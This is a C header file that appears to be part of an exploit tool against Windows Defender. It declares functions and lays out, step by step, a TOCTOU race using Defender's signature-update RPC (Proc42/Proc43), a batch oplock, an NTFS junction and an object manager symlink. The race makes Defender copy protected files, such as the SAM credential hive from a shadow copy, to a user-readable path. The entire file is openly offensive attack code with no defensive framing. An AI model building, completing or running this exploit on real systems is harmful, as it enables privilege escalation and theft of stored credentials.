#pragma once
#include "common.h"

// Execute the TOCTOU race against Defender's signature update path.
//
// wszUpdateDir  — path to the staged update directory (from PrepareUpdateDirectory)
// wszVSSDevice  — VSS device path (e.g. \Device\HarddiskVolumeShadowCopy3)
// wszTargetFile — relative path under VSS to read (e.g. \Windows\System32\config\SAM)
// wszOutFile    — on success, path where Defender copied the target file (user-readable)
//
// This function:
// 1. Triggers Defender RPC Proc42_ServerMpUpdateEngineSignature
// 2. Takes batch oplock on mpasbase.vdm when Defender opens it
// 3. On oplock break: renames dir, creates junction → \BaseNamedObjects\Restricted
// 4. Creates object manager symlink: Restricted\mpasbase.vdm → VSS target
// 5. Releases oplock so Defender follows the chain
BOOL ExecuteRace(
    const WCHAR* wszUpdateDir,
    const WCHAR* wszVSSDevice,
    const WCHAR* wszTargetFile,
    WCHAR* wszOutFile
);

// Create an NTFS junction point from wszJunction to wszTarget (NT path).
BOOL CreateJunctionPoint(const WCHAR* wszJunction, const WCHAR* wszTargetNT);

// Create an object manager symbolic link.
BOOL CreateObjMgrSymlink(const WCHAR* wszLinkPath, const WCHAR* wszTarget);

// Trigger Defender signature update via RPC.
BOOL TriggerDefenderUpdate(const WCHAR* wszUpdateDir);

// Roll Defender's engine signature back via Proc43 — gives our staged update
// a matching delta base so Proc42 doesn't reject it as an invalid update.
BOOL RollbackDefenderEngine(void);
